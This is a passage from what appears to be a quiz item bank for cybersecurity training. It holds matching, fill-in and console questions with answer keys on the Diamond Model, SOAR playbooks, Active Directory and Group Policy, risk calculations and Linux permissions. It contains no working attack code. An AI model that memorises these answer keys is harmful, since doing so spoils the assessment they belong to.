          "cdn-updates[.]net",
          "Acme Corp Finance Workstations",
        ],
        correctOption: "cdn-updates[.]net",
      },
      {
        id: "victim",
        label: "Victim",
        options: [
          "APT-Midnight",
          "Macro Phishing + Cobalt Strike",
          "cdn-updates[.]net",
          "Acme Corp Finance Workstations",
        ],
        correctOption: "Acme Corp Finance Workstations",
      },
    ],
    explanation:
      "Adversary = threat actor (`APT-Midnight`); Capability = tools/TTPs (`Macro Phishing + Cobalt Strike`); Infrastructure = C2/delivery domain (`cdn-updates[.]net`); Victim = target (`Acme Corp Finance Workstations`).",
  },
  {
    id: "prac-diamond-2",
    kind: "diagram_match",
    sourceType: "practical",
    category: "DIAMOND MODEL OF INTRUSION ANALYSIS",
    prompt: "Map the Diamond Model vertices for this hospital breach: 'A ransomware affiliate exploited an unpatched VPN using Mimikatz & LockBit payloads routed through compromised VPS 198.51.100.44 to encrypt Metro Hospital's EHR server.'",
    diagramType: "diamond_model",
    diagramData: {
      subtitle: "Incident: Hospital Ransomware Intrusion",
      scenario: "Ransomware Affiliate -> Mimikatz + LockBit -> VPS 198.51.100.44 -> Metro Hospital EHR",
    },
    slots: [
      {
        id: "adversary",
        label: "Adversary",
        options: [
          "Ransomware Affiliate",
          "Mimikatz & LockBit Payload",
          "Compromised VPS 198.51.100.44",
          "Metro Hospital EHR Server",
        ],
        correctOption: "Ransomware Affiliate",
      },
      {
        id: "capability",
        label: "Capability",
        options: [
          "Ransomware Affiliate",
          "Mimikatz & LockBit Payload",
          "Compromised VPS 198.51.100.44",
          "Metro Hospital EHR Server",
        ],
        correctOption: "Mimikatz & LockBit Payload",
      },
      {
        id: "infrastructure",
        label: "Infrastructure",
        options: [
          "Ransomware Affiliate",
          "Mimikatz & LockBit Payload",
          "Compromised VPS 198.51.100.44",
          "Metro Hospital EHR Server",
        ],
        correctOption: "Compromised VPS 198.51.100.44",
      },
      {
        id: "victim",
        label: "Victim",
        options: [
          "Ransomware Affiliate",
          "Mimikatz & LockBit Payload",
          "Compromised VPS 198.51.100.44",
          "Metro Hospital EHR Server",
        ],
        correctOption: "Metro Hospital EHR Server",
      },
    ],
    explanation:
      "The affiliate is the Adversary, Mimikatz + LockBit are the Capabilities, VPS `198.51.100.44` is the Infrastructure, and the Hospital EHR Server is the Victim.",
  },
  {
    id: "prac-diamond-3",
    kind: "diagram_match",
    sourceType: "practical",
    category: "DIAMOND MODEL OF INTRUSION ANALYSIS",
    prompt: "Classify the Diamond Model vertices for this web skimming attack: 'Magecart Group 8 injected a JavaScript credit-card skimmer delivered from analytics-sync[.]org onto ShopFast's checkout portal.'",
    diagramType: "diamond_model",
    diagramData: {
      subtitle: "Incident: E-Commerce Web Skimmer",
      scenario: "Magecart Group 8 -> JS Skimmer -> analytics-sync[.]org -> ShopFast Checkout Portal",
    },
    slots: [
      {
        id: "adversary",
        label: "Adversary",
        options: [
          "Magecart Group 8",
          "JavaScript Card Skimmer",
          "analytics-sync[.]org",
          "ShopFast Checkout Portal",
        ],
        correctOption: "Magecart Group 8",
      },
      {
        id: "capability",
        label: "Capability",
        options: [
          "Magecart Group 8",
          "JavaScript Card Skimmer",
          "analytics-sync[.]org",
          "ShopFast Checkout Portal",
        ],
        correctOption: "JavaScript Card Skimmer",
      },
      {
        id: "infrastructure",
        label: "Infrastructure",
        options: [
          "Magecart Group 8",
          "JavaScript Card Skimmer",
          "analytics-sync[.]org",
          "ShopFast Checkout Portal",
        ],
        correctOption: "analytics-sync[.]org",
      },
      {
        id: "victim",
        label: "Victim",
        options: [
          "Magecart Group 8",
          "JavaScript Card Skimmer",
          "analytics-sync[.]org",
          "ShopFast Checkout Portal",
        ],
        correctOption: "ShopFast Checkout Portal",
      },
    ],
    explanation:
      "`Magecart Group 8` = Adversary, `JavaScript Card Skimmer` = Capability, `analytics-sync[.]org` = Infrastructure, `ShopFast Checkout Portal` = Victim.",
  },
  {
    id: "prac-diamond-4",
    kind: "fill_blank",
    sourceType: "practical",
    category: "DIAMOND MODEL OF INTRUSION ANALYSIS",
    prompt: "Complete the four core vertices of the Diamond Model of Intrusion Analysis.",
    template: "1. {{0}} (who)  2. {{1}} (tools/methods)  3. {{2}} (servers/IPs/domains)  4. {{3}} (target)",
    blanks: [
      {
        label: "Vertex 1 (Who)",
        placeholder: "A...",
        acceptedAnswers: ["Adversary"],
      },
      {
        label: "Vertex 2 (Tools/Methods)",
        placeholder: "C...",
        acceptedAnswers: ["Capability", "Capabilities"],
      },
      {
        label: "Vertex 3 (Servers/Domains)",
        placeholder: "I...",
        acceptedAnswers: ["Infrastructure"],
      },
      {
        label: "Vertex 4 (Target)",
        placeholder: "V...",
        acceptedAnswers: ["Victim"],
      },
    ],
    explanation:
      "The Diamond Model connects four core vertices in every intrusion event: Adversary, Capability, Infrastructure, and Victim.",
  },
  {
    id: "prac-diamond-5",
    kind: "console_mcq",
    sourceType: "practical",
    category: "DIAMOND MODEL OF INTRUSION ANALYSIS",
    prompt: "Review this Threat Intelligence pivot log. Which Diamond Model element allowed analysts to link Incident A and Incident B?",
    console: {
      title: "Threat Intel Pivot Console",
      shell: "log",
      lines: [
        "Incident A (University): Malware=CustomLoader.exe | C2=91.199.212.52 | Victim=Uni-DB",
        "Incident B (Logistics):  Malware=PowerDrop.ps1   | C2=91.199.212.52 | Victim=Freight-DC",
        "[PIVOT MATCH] Shared C2 IP 91.199.212.52 across both intrusions -> Linked to Activity Thread #14",
      ],
      highlightLines: [3],
    },
    options: [
      "Infrastructure (shared C2 IP address `91.199.212.52`)",
      "Victim (both organizations are in the same building)",
      "Capability (both used the exact same executable)",
      "SOAR Playbook (both used the same firewall)",
    ],
    correctOptionIndex: 0,
    explanation:
      "Even though the malware capabilities and victims differed, pivoting on the shared C2 IP (`91.199.212.52` — Infrastructure) links both events to the same intrusion campaign.",
  },
  {
    id: "prac-diamond-6",
    kind: "fill_blank",
    sourceType: "practical",
    category: "DIAMOND MODEL OF INTRUSION ANALYSIS",
    prompt: "An analyst inspects an incident report and sees a compromised staging domain `update-cdn[.]xyz` delivering a malicious `.dll` payload. Fill in the Diamond Model element for each artifact.",
    template: "update-cdn[.]xyz = {{0}} | malicious .dll payload = {{1}}",
    blanks: [
      {
        label: "Element for update-cdn[.]xyz",
        placeholder: "Diamond vertex",
        acceptedAnswers: ["Infrastructure"],
      },
      {
        label: "Element for malicious .dll",
        placeholder: "Diamond vertex",
        acceptedAnswers: ["Capability"],
      },
    ],
    explanation:
      "Domains, IPs, and staging servers represent Infrastructure; malware binaries, exploits, and scripts represent Capability.",
  },

  // =========================================================================
  // 5. SOAR & SECURITY AUTOMATION (6 items)
  // =========================================================================
  {
    id: "prac-soar-1",
    kind: "diagram_match",
    sourceType: "practical",
    category: "SOAR & SECURITY AUTOMATION",
    prompt: "Arrange the automated steps into the correct 4-stage SOAR Phishing Playbook pipeline.",
    diagramType: "soar_flow",
    diagramData: {
      subtitle: "SOAR Phishing Triage & Containment Playbook",
      scenario: "An employee reports a suspicious email with an attachment and URL.",
    },
    slots: [
      {
        id: "ingest",
        label: "1. Trigger / Ingest",
        options: [
          "SIEM/Mailbox forwards phishing alert to SOAR",
          "Extract URL & SHA-256 hash; query Threat Intel API",
          "Score confidence >= 90% & check VIP exemption",
          "Quarantine email & block malicious domain on firewall",
        ],
        correctOption: "SIEM/Mailbox forwards phishing alert to SOAR",
      },
      {
        id: "enrich",
        label: "2. Enrich",
        options: [
          "SIEM/Mailbox forwards phishing alert to SOAR",
          "Extract URL & SHA-256 hash; query Threat Intel API",
          "Score confidence >= 90% & check VIP exemption",
          "Quarantine email & block malicious domain on firewall",
        ],
        correctOption: "Extract URL & SHA-256 hash; query Threat Intel API",
      },
      {
        id: "decide",
        label: "3. Decide / Gate",
        options: [
          "SIEM/Mailbox forwards phishing alert to SOAR",
          "Extract URL & SHA-256 hash; query Threat Intel API",
          "Score confidence >= 90% & check VIP exemption",
          "Quarantine email & block malicious domain on firewall",
        ],
        correctOption: "Score confidence >= 90% & check VIP exemption",
      },
      {
        id: "respond",
        label: "4. Orchestrate / Respond",
        options: [
          "SIEM/Mailbox forwards phishing alert to SOAR",
          "Extract URL & SHA-256 hash; query Threat Intel API",
          "Score confidence >= 90% & check VIP exemption",
          "Quarantine email & block malicious domain on firewall",
        ],
        correctOption: "Quarantine email & block malicious domain on firewall",
      },
    ],
    explanation:
      "A SOAR playbook flows from Trigger/Ingest -> Enrich (threat intel/context) -> Decide (thresholds & guardrails) -> Respond/Contain (quarantine, block, isolate).",
  },
  {
    id: "prac-soar-2",
    kind: "diagram_match",
    sourceType: "practical",
    category: "SOAR & SECURITY AUTOMATION",
    prompt: "Complete this SOAR Endpoint Malware Containment Playbook with human-in-the-loop safety.",
    diagramType: "soar_flow",
    diagramData: {
      subtitle: "SOAR Malware Containment Workflow",
      scenario: "EDR detects suspicious PowerShell activity on a server.",
    },
    slots: [
      {
        id: "ingest",
        label: "1. Trigger / Ingest",
        options: [
          "EDR sends High-Severity Malware Alert to SOAR",
          "Collect process tree, signed-in user & recent auth logs",
          "Check if asset is a Domain Controller; prompt analyst approval",
          "Trigger EDR host isolation & revoke active session tokens",
        ],
        correctOption: "EDR sends High-Severity Malware Alert to SOAR",
      },
      {
        id: "enrich",
        label: "2. Enrich",
        options: [
          "EDR sends High-Severity Malware Alert to SOAR",
          "Collect process tree, signed-in user & recent auth logs",
          "Check if asset is a Domain Controller; prompt analyst approval",
          "Trigger EDR host isolation & revoke active session tokens",
        ],
        correctOption: "Collect process tree, signed-in user & recent auth logs",
      },
      {
        id: "decide",
        label: "3. Decide / Guardrail",
        options: [
          "EDR sends High-Severity Malware Alert to SOAR",
          "Collect process tree, signed-in user & recent auth logs",
          "Check if asset is a Domain Controller; prompt analyst approval",
          "Trigger EDR host isolation & revoke active session tokens",
        ],
        correctOption: "Check if asset is a Domain Controller; prompt analyst approval",
      },
      {
        id: "respond",
        label: "4. Orchestrate / Contain",
        options: [
          "EDR sends High-Severity Malware Alert to SOAR",
          "Collect process tree, signed-in user & recent auth logs",
          "Check if asset is a Domain Controller; prompt analyst approval",
          "Trigger EDR host isolation & revoke active session tokens",
        ],
        correctOption: "Trigger EDR host isolation & revoke active session tokens",
      },
    ],
    explanation:
      "Critical assets like Domain Controllers should pass a Decide/Approval guardrail before automated host isolation so business operations aren't disrupted by a false positive.",
  },
  {
    id: "prac-soar-3",
    kind: "fill_blank",
    sourceType: "practical",
    category: "SOAR & SECURITY AUTOMATION",
    prompt: "Fill in the missing SOAR playbook terminology to complete the automated response configuration.",
    console: {
      title: "soar-playbook-ransomware.yml",
      shell: "log",
      lines: [
        "name: Auto-Contain Confirmed Ransomware",
        "trigger: siem.alert.severity == 'CRITICAL'",
        "steps:",
        "  - enrich_hash: virustotal_lookup(alert.sha256)",
        "  - condition: vt_malicious_votes >= 15 and asset.is_dc == false",
        "  - respond: edr.isolate_host(alert.hostname)",
      ],
      highlightLines: [2, 4, 6],
    },
    template: "A predefined SOAR workflow is called a {{0}}. Connecting SIEM, Threat Intel, and EDR together is {{1}}.",
    blanks: [
      {
        label: "Predefined Workflow Name",
        placeholder: "p...",
        acceptedAnswers: ["playbook", "runbook"],
      },
      {
        label: "SOAR 'O' Capability",
        placeholder: "O...",
        acceptedAnswers: ["Orchestration"],
      },
    ],
    explanation:
      "A `playbook` defines the automated step-by-step response workflow; `Orchestration` integrates disparate security tools (SIEM, Threat Intel, EDR, Firewall) into one pipeline.",
  },
  {
    id: "prac-soar-4",
    kind: "console_mcq",
    sourceType: "practical",
    category: "SOAR & SECURITY AUTOMATION",
    prompt: "Read the SOAR execution log below. Why did step 4 NOT automatically isolate the server?",
    console: {
      title: "SOAR Playbook Run #8841",
      shell: "log",
      lines: [
        "[STEP 1] Trigger: Brute-force alert on host DC-01 (10.10.1.5)",
        "[STEP 2] Enrich: Source IP 45.88.12.90 flagged malicious (Confidence: 95%)",
        "[STEP 3] Guardrail Check: Target host DC-01 tagged 'Tier-0 Domain Controller'",
        "[STEP 4] Action: Skipped auto-isolation -> Escalated to Tier-2 SOC Analyst for approval",
      ],
      highlightLines: [3, 4],
    },
    options: [
      "A guardrail prevented automated containment from taking down a critical Tier-0 Domain Controller without human approval",
      "The SIEM failed to collect authentication logs",
      "The threat intelligence feed reported the IP as harmless",
      "SOAR platforms cannot integrate with Domain Controllers",
    ],
    correctOptionIndex: 0,
    explanation:
      "Auto-isolating a Domain Controller could cause a domain-wide authentication outage. Guardrails escalate high-impact containment actions on Tier-0 assets to an analyst.",
  },
  {
    id: "prac-soar-5",
    kind: "console_mcq",
    sourceType: "practical",
    category: "SOAR & SECURITY AUTOMATION",
    prompt: "A SOC receives 1,500 alerts per day. Look at the comparison below. Which capability is uniquely provided by SOAR rather than SIEM alone?",
    console: {
      title: "SOC Stack Telemetry",
      shell: "log",
      lines: [
        "SIEM: Ingests firewall, AD, and EDR logs -> Correlates -> Fires Alert #4021",
        "SOAR: Receives Alert #4021 -> Queries VirusTotal -> Creates Jira Ticket -> Blocks IP on Palo Alto Firewall",
      ],
      highlightLines: [2],
    },
    options: [
      "Coordinating cross-tool API actions and automating containment/ticketing responses",
      "Storing raw syslog records for 12-month compliance retention",
      "Replacing all firewalls and endpoint agents",
      "Generating password complexity rules in Active Directory",
    ],
    correctOptionIndex: 0,
    explanation:
      "SIEM focuses on log collection, correlation, and alerting; SOAR executes automated enrichment, ticketing, and cross-tool containment actions.",
  },
  {
    id: "prac-soar-6",
    kind: "fill_blank",
    sourceType: "practical",
    category: "SOAR & SECURITY AUTOMATION",
    prompt: "What does the acronym SOAR stand for?",
    template: "Security {{0}}, {{1}}, and {{2}}",
    blanks: [
      {
        label: "O",
        placeholder: "O...",
        acceptedAnswers: ["Orchestration"],
      },
      {
        label: "A",
        placeholder: "A...",
        acceptedAnswers: ["Automation"],
      },
      {
        label: "R",
        placeholder: "R...",
        acceptedAnswers: ["Response"],
      },
    ],
    explanation: "SOAR stands for Security Orchestration, Automation, and Response.",
  },

  // =========================================================================
  // 6. MICROSOFT SERVER & DOMAIN CONFIG (8 items)
  // =========================================================================
  {
    id: "prac-ms-1",
    kind: "diagram_match",
    sourceType: "practical",
    category: "GROUP POLICY / GPO",
    prompt: "Match the Windows Group Policy processing order (LSDOU) from lowest precedence (applied first) to highest precedence (applied last / wins by default).",
    diagramType: "ad_hierarchy",
    diagramData: {
      subtitle: "Active Directory GPO Processing Order (LSDOU)",
      scenario: "Later GPOs overwrite earlier ones unless Enforced/Block Inheritance is set.",
    },
    slots: [
      {
        id: "first",
        label: "1st Applied (Lowest Precedence)",
        options: ["Local Policy", "Site GPO", "Domain GPO", "Organizational Unit (OU) GPO"],
        correctOption: "Local Policy",
      },
      {
        id: "second",
        label: "2nd Applied",
        options: ["Local Policy", "Site GPO", "Domain GPO", "Organizational Unit (OU) GPO"],
        correctOption: "Site GPO",
      },
      {
        id: "third",
        label: "3rd Applied",
        options: ["Local Policy", "Site GPO", "Domain GPO", "Organizational Unit (OU) GPO"],
        correctOption: "Domain GPO",
      },
      {
        id: "fourth",
        label: "4th Applied (Highest Precedence)",
        options: ["Local Policy", "Site GPO", "Domain GPO", "Organizational Unit (OU) GPO"],
        correctOption: "Organizational Unit (OU) GPO",
      },
    ],
    explanation:
      "Remember **LSDOU**: Local -> Site -> Domain -> Organizational Unit. The OU GPO applies last and therefore wins conflicts by default.",
  },
  {
    id: "prac-ms-2",
    kind: "diagram_match",
    sourceType: "practical",
    category: "ACTIVE DIRECTORY DOMAIN SERVICES",
    prompt: "Match each Active Directory Domain Services (AD DS) object/container to its administrative purpose.",
    diagramType: "ad_hierarchy",
    diagramData: {
      subtitle: "Active Directory Domain Services Structure",
      scenario: "Designing an enterprise Windows Server domain for 400 employees.",
    },
    slots: [
      {
        id: "first",
        label: "Organizational Unit (OU)",
        options: [
          "Container for organizing users/computers to link GPOs and delegate admin control",
          "Assigns shared folder & NTFS permissions to groups of users",
          "Authenticates domain logins and issues Kerberos tickets",
          "Top-level security & schema boundary containing one or more domains",
        ],
        correctOption:
          "Container for organizing users/computers to link GPOs and delegate admin control",
      },
      {
        id: "second",
        label: "Security Group",
        options: [
          "Container for organizing users/computers to link GPOs and delegate admin control",
          "Assigns shared folder & NTFS permissions to groups of users",
          "Authenticates domain logins and issues Kerberos tickets",
          "Top-level security & schema boundary containing one or more domains",
        ],
        correctOption: "Assigns shared folder & NTFS permissions to groups of users",
      },
      {
        id: "third",
        label: "Domain Controller (DC)",
        options: [
          "Container for organizing users/computers to link GPOs and delegate admin control",
          "Assigns shared folder & NTFS permissions to groups of users",
          "Authenticates domain logins and issues Kerberos tickets",
          "Top-level security & schema boundary containing one or more domains",
        ],
        correctOption: "Authenticates domain logins and issues Kerberos tickets",
      },
      {
        id: "fourth",
        label: "AD Forest",
        options: [
          "Container for organizing users/computers to link GPOs and delegate admin control",
          "Assigns shared folder & NTFS permissions to groups of users",
          "Authenticates domain logins and issues Kerberos tickets",
          "Top-level security & schema boundary containing one or more domains",
        ],
        correctOption: "Top-level security & schema boundary containing one or more domains",
      },
    ],
    explanation:
      "OUs structure objects for GPOs/delegation; Security Groups control resource permissions; Domain Controllers handle Kerberos/LDAP authentication; the Forest is the top-level AD boundary.",
  },
  {
    id: "prac-ms-3",
    kind: "fill_blank",
    sourceType: "practical",
    category: "GROUP POLICY / GPO",
    prompt: "You updated a GPO on the Windows Domain Controller. Fill in the command to force an immediate Group Policy refresh on a client workstation.",
    template: "C:\\> {{0}} {{1}}",
    blanks: [
      {
        label: "Command",
        placeholder: "gp...",
        acceptedAnswers: ["gpupdate"],
      },
      {
        label: "Force Flag",
        placeholder: "/...",
        acceptedAnswers: ["/force"],
      },
    ],
    explanation: "`gpupdate /force` reapplies all computer and user Group Policy settings immediately.",
  },
  {
    id: "prac-ms-4",
    kind: "fill_blank",
    sourceType: "practical",
    category: "GROUP POLICY / GPO",
    prompt: "Fill in the Windows command used to display a summary of the Group Policy settings currently applied to the logged-on user and computer.",
    template: "C:\\> {{0}} {{1}}",
    blanks: [
      {
        label: "Command",
        placeholder: "gp...",
        acceptedAnswers: ["gpresult"],
      },
      {
        label: "Summary Flag",
        placeholder: "/...",
        acceptedAnswers: ["/r"],
      },
    ],
    explanation: "`gpresult /r` displays the Resultant Set of Policy (RSoP) summary in the command prompt.",
  },
  {
    id: "prac-ms-5",
    kind: "console_mcq",
    sourceType: "practical",
    category: "GROUP POLICY / GPO",
    prompt: "A domain admin linked 'USB-Block-Policy' to the `OU=Finance` container, but PC-FIN-09 still allows USB drives. Inspect `gpresult /r`. Why didn't the GPO apply?",
    console: {
      title: "C:\\Windows\\system32> gpresult /r /scope computer",
      shell: "windows",
      lines: [
        "COMPUTER SETTINGS",
        "    CN=PC-FIN-09,CN=Computers,DC=corp,DC=local",
        "    Applied Group Policy Objects",
        "        Default Domain Policy",
        "    The following GPOs were not applied because they were filtered out",
        "        Local Group Policy",
      ],
      highlightLines: [2, 4],
    },
    options: [
      "`PC-FIN-09` is still inside the default `CN=Computers` container instead of `OU=Finance`",
      "The `Default Domain Policy` must be deleted before any OU GPO can run",
      "USB blocking only works on Linux clients",
      "Local Group Policy always overrides Domain and OU GPOs",
    ],
    correctOptionIndex: 0,
    explanation:
      "Line 2 shows the computer's Distinguished Name is `CN=PC-FIN-09,CN=Computers,DC=corp,DC=local`. Moving the computer object into `OU=Finance` will cause `USB-Block-Policy` to apply.",
  },
  {
    id: "prac-ms-6",
    kind: "console_mcq",
    sourceType: "practical",
    category: "ACTIVE DIRECTORY DOMAIN SERVICES",
    prompt: "A technician tries to join a new Windows workstation to `corp.local`, but it fails with 'An Active Directory Domain Controller could not be contacted'. Inspect the client's `ipconfig /all`. What must be fixed?",
    console: {
      title: "Workstation Network Config — ipconfig /all",
      shell: "windows",
      lines: [
        "   IPv4 Address. . . . . . . . . . . : 10.10.20.55(Preferred)",
        "   Subnet Mask . . . . . . . . . . . : 255.255.255.0",
        "   Default Gateway . . . . . . . . . : 10.10.20.1",
        "   DNS Servers . . . . . . . . . . . : 8.8.8.8",
        "   (Internal Domain Controller IP: 10.10.1.10)",
      ],
      highlightLines: [4, 5],
    },
    options: [
      "Point the client's DNS Server to the internal AD DNS / Domain Controller (`10.10.1.10`) instead of `8.8.8.8`",
      "Change the subnet mask to `255.255.255.255`",
      "Disable Active Directory Domain Services on the Domain Controller",
      "Switch the client IP to an APIPA address (`169.254.x.x`)",
    ],
    correctOptionIndex: 0,
    explanation:
      "Active Directory relies on internal DNS SRV records (`_ldap._tcp.dc._msdcs.corp.local`) to locate Domain Controllers. Public DNS (`8.8.8.8`) cannot resolve internal AD domains.",
  },
  {
    id: "prac-ms-7",
    kind: "fill_blank",
    sourceType: "practical",
    category: "ACTIVE DIRECTORY DOMAIN SERVICES",
    prompt: "An employee `j.reyes` left the company. Fill in the Windows CLI command to immediately disable the domain user account.",
    template: "C:\\> net user j.reyes {{0}} /domain",
    blanks: [
      {
        label: "Disable Flag",
        placeholder: "/active:...",
        acceptedAnswers: ["/active:no"],
      },
    ],
    explanation:
      "`net user j.reyes /active:no /domain` disables the domain account immediately while preserving audit logs and group history.",
  },
  {
    id: "prac-ms-8",
    kind: "fill_blank",
    sourceType: "practical",
    category: "ACTIVE DIRECTORY DOMAIN SERVICES",
    prompt: "Complete the PowerShell cmdlet to join a Windows computer to the `corp.local` Active Directory domain and restart it.",
    template: "PS C:\\> {{0}} -DomainName corp.local -Restart",
    blanks: [
      {
        label: "PowerShell Cmdlet",
        placeholder: "Add-...",
        acceptedAnswers: ["Add-Computer"],
      },
    ],
    explanation:
      "`Add-Computer -DomainName corp.local -Restart` joins a Windows host to an Active Directory domain via PowerShell.",
  },

  // =========================================================================
  // 7. RISK MANAGEMENT (6 items)
  // =========================================================================
  {
    id: "prac-risk-1",
    kind: "fill_blank",
    sourceType: "practical",
    category: "CIA TRIAD & RISK",
    prompt: "A database server has an Asset Value (AV) of $50,000. A ransomware event has an Exposure Factor (EF) of 40% (0.40) and an Annualized Rate of Occurrence (ARO) of 0.5 (once every 2 years). Calculate the SLE and ALE (numbers only).",
    template: "Single Loss Expectancy (SLE) = $ {{0}} | Annualized Loss Expectancy (ALE) = $ {{1}}",
    blanks: [
      {
        label: "SLE ($)",
        placeholder: "AV × EF",
        acceptedAnswers: ["20000", "20,000"],
      },
      {
        label: "ALE ($)",
        placeholder: "SLE × ARO",
        acceptedAnswers: ["10000", "10,000"],
      },
    ],
    explanation:
      "`SLE = AV × EF = $50,000 × 0.40 = $20,000`. `ALE = SLE × ARO = $20,000 × 0.5 = $10,000/year`.",
  },
  {
    id: "prac-risk-2",
    kind: "diagram_match",
    sourceType: "practical",
    category: "CIA TRIAD & RISK",
    prompt: "Match each risk management scenario to the correct Risk Response strategy.",
    diagramType: "risk_response",
    diagramData: {
      subtitle: "Risk Treatment / Response Matrix",
      scenario: "Management decides how to handle four identified cybersecurity risks.",
    },
    slots: [
      {
        id: "avoid",
        label: "Risk Avoidance",
        options: [
          "Decommission a legacy unpatchable FTP server completely",
          "Enable MFA and patch the web application firewall",
          "Purchase a cyber-liability insurance policy",
          "Document a low-impact risk and monitor without new controls",
        ],
        correctOption: "Decommission a legacy unpatchable FTP server completely",
      },
      {
        id: "mitigate",
        label: "Risk Mitigation (Reduction)",
        options: [
          "Decommission a legacy unpatchable FTP server completely",
          "Enable MFA and patch the web application firewall",
          "Purchase a cyber-liability insurance policy",
          "Document a low-impact risk and monitor without new controls",
        ],
        correctOption: "Enable MFA and patch the web application firewall",
      },
      {
        id: "transfer",
        label: "Risk Transference",
        options: [
          "Decommission a legacy unpatchable FTP server completely",
          "Enable MFA and patch the web application firewall",
          "Purchase a cyber-liability insurance policy",
          "Document a low-impact risk and monitor without new controls",
        ],
        correctOption: "Purchase a cyber-liability insurance policy",
      },
      {
        id: "accept",
        label: "Risk Acceptance",
        options: [
          "Decommission a legacy unpatchable FTP server completely",
          "Enable MFA and patch the web application firewall",
          "Purchase a cyber-liability insurance policy",
          "Document a low-impact risk and monitor without new controls",
        ],
        correctOption: "Document a low-impact risk and monitor without new controls",
      },
    ],
    explanation:
      "Avoid = stop the risky activity; Mitigate = add controls (MFA/WAF) to lower likelihood/impact; Transfer = shift financial impact (insurance/outsourcing); Accept = acknowledge and retain low/cost-prohibitive risk.",
  },
  {
    id: "prac-risk-3",
    kind: "diagram_match",
    sourceType: "practical",
    category: "SECURITY CONTROLS",
    prompt: "Classify each security control example into its primary control category.",
    diagramType: "risk_response",
    diagramData: {
      subtitle: "Security Control Functions",
      scenario: "Defense-in-depth combines controls before, during, and after an incident.",
    },
    slots: [
      {
        id: "avoid",
        label: "Preventive Control",
        options: [
          "Firewall deny-all rule & MFA enforcement",
          "SIEM alerting & intrusion detection (IDS) logs",
          "Restoring clean systems from immutable backups",
          "Legal warning login banner & security cameras",
        ],
        correctOption: "Firewall deny-all rule & MFA enforcement",
      },
      {
        id: "mitigate",
        label: "Detective Control",
        options: [
          "Firewall deny-all rule & MFA enforcement",
          "SIEM alerting & intrusion detection (IDS) logs",
          "Restoring clean systems from immutable backups",
          "Legal warning login banner & security cameras",
        ],
        correctOption: "SIEM alerting & intrusion detection (IDS) logs",
      },
      {
        id: "transfer",
        label: "Corrective Control",
        options: [
          "Firewall deny-all rule & MFA enforcement",
          "SIEM alerting & intrusion detection (IDS) logs",
          "Restoring clean systems from immutable backups",
          "Legal warning login banner & security cameras",
        ],
        correctOption: "Restoring clean systems from immutable backups",
      },
      {
        id: "accept",
        label: "Deterrent Control",
        options: [
          "Firewall deny-all rule & MFA enforcement",
          "SIEM alerting & intrusion detection (IDS) logs",
          "Restoring clean systems from immutable backups",
          "Legal warning login banner & security cameras",
        ],
        correctOption: "Legal warning login banner & security cameras",
      },
    ],
    explanation:
      "Preventive stops attacks (firewall/MFA); Detective discovers events (SIEM/IDS); Corrective recovers systems (backups/patching); Deterrent discourages attackers (warning banners/cameras).",
  },
  {
    id: "prac-risk-4",
    kind: "fill_blank",
    sourceType: "practical",
    category: "CIA TRIAD & RISK",
    prompt: "In Business Continuity & Disaster Recovery planning, identify the two key recovery metrics (use 3-letter acronyms).",
    template: "Maximum tolerable downtime to restore service: {{0}} | Maximum tolerable data loss window: {{1}}",
    blanks: [
      {
        label: "Max Downtime Metric",
        placeholder: "R_O",
        acceptedAnswers: ["RTO"],
      },
      {
        label: "Max Data Loss Metric",
        placeholder: "R_O",
        acceptedAnswers: ["RPO"],
      },
    ],
    explanation:
      "RTO (Recovery Time Objective) = max acceptable downtime after a disruption; RPO (Recovery Point Objective) = max acceptable age of recovered data (data loss window).",
  },
  {
    id: "prac-risk-5",
    kind: "console_mcq",
    sourceType: "practical",
    category: "CIA TRIAD & RISK",
    prompt: "Examine this risk register output. Using risk-based prioritization, which vulnerability should the team remediate FIRST?",
    console: {
      title: "Risk Register — Prioritization Queue",
      shell: "log",
      lines: [
        "ID     Asset                CVSS   Internet-Facing?  Exploit Available?  Business Impact",
        "V-101  Test Printer         9.8    No (Isolated VLAN) Yes                 Low",
        "V-102  Payment API Gateway  9.1    Yes               Yes (Active)        Critical",
        "V-103  Internal Wiki        7.5    No                No                  Medium",
        "V-104  Dev Sandbox          8.2    No                No                  Low",
      ],
      highlightLines: [3],
    },
    options: [
      "V-102 (Payment API Gateway) — internet-facing, actively exploited, critical business impact",
      "V-101 (Test Printer) — purely because its raw CVSS number is 9.8",
      "V-103 (Internal Wiki) — because it has medium business impact",
      "V-104 (Dev Sandbox) — because developers log in daily",
    ],
    correctOptionIndex: 0,
    explanation:
      "Effective risk management weighs exposure, active exploitation, and business criticality alongside CVSS. An internet-facing Payment API with active exploits (`V-102`) poses far higher real risk than an isolated printer.",
  },
  {
    id: "prac-risk-6",
    kind: "fill_blank",
    sourceType: "practical",
    category: "CIA TRIAD & RISK",
    prompt: "Complete the risk terminology: Risk remaining AFTER security controls are applied is called {{0}} Risk.",
    template: "Remaining risk after controls = {{0}} Risk",
    blanks: [
      {
        label: "Risk Term",
        placeholder: "R...",
        acceptedAnswers: ["Residual"],
      },
    ],
    explanation:
      "Inherent risk exists before controls; Residual risk is what remains after safeguards/controls are implemented.",
  },

  // =========================================================================
  // 8. LINUX COMMANDS (BASICS) (10 items)
  // =========================================================================
  {
    id: "prac-linux-1",
    kind: "console_mcq",
    sourceType: "practical",
    category: "LINUX SECURITY",
    prompt: "Inspect the `ls -la` output below. What security flaw exists on `/opt/scripts/backup.sh`?",
    console: {
      title: "root@srv:~# ls -la /opt/scripts/",
      shell: "linux",
      lines: [
        "total 16",
        "drwxr-xr-x 2 root root 4096 Dec 14 08:00 .",
        "drwxr-xr-x 4 root root 4096 Dec 10 12:15 ..",
        "-rwxrwxrwx 1 root root  842 Dec 14 08:00 backup.sh",
      ],
      highlightLines: [4],
    },
    options: [
      "It is world-writable and world-executable (`777`), allowing any local user to tamper with a root-owned script",
      "The file is missing read permissions for the owner `root`",
      "It is a directory instead of a regular file",
      "No flaw exists because `root` owns the file",
    ],
    correctOptionIndex: 0,
    explanation:
      "`-rwxrwxrwx` (mode `777`) grants read, write, and execute permissions to Owner, Group, and Others. Any unprivileged user could inject malicious commands into `backup.sh`.",
  },
  {
    id: "prac-linux-2",
    kind: "console_mcq",
    sourceType: "practical",
    category: "LINUX SECURITY",
    prompt: "You run `ps aux` while investigating high CPU usage on a web server. Which PID should you investigate immediately?",
    console: {
      title: "analyst@web02:~$ ps aux | head -n 6",
      shell: "linux",
      lines: [
        "USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND",
        "root         1  0.0  0.1 168920 11240 ?        Ss   Dec01   0:18 /sbin/init",
        "www-data  1042  0.2  0.8 245120 32100 ?        S    Dec01   1:12 nginx: worker process",
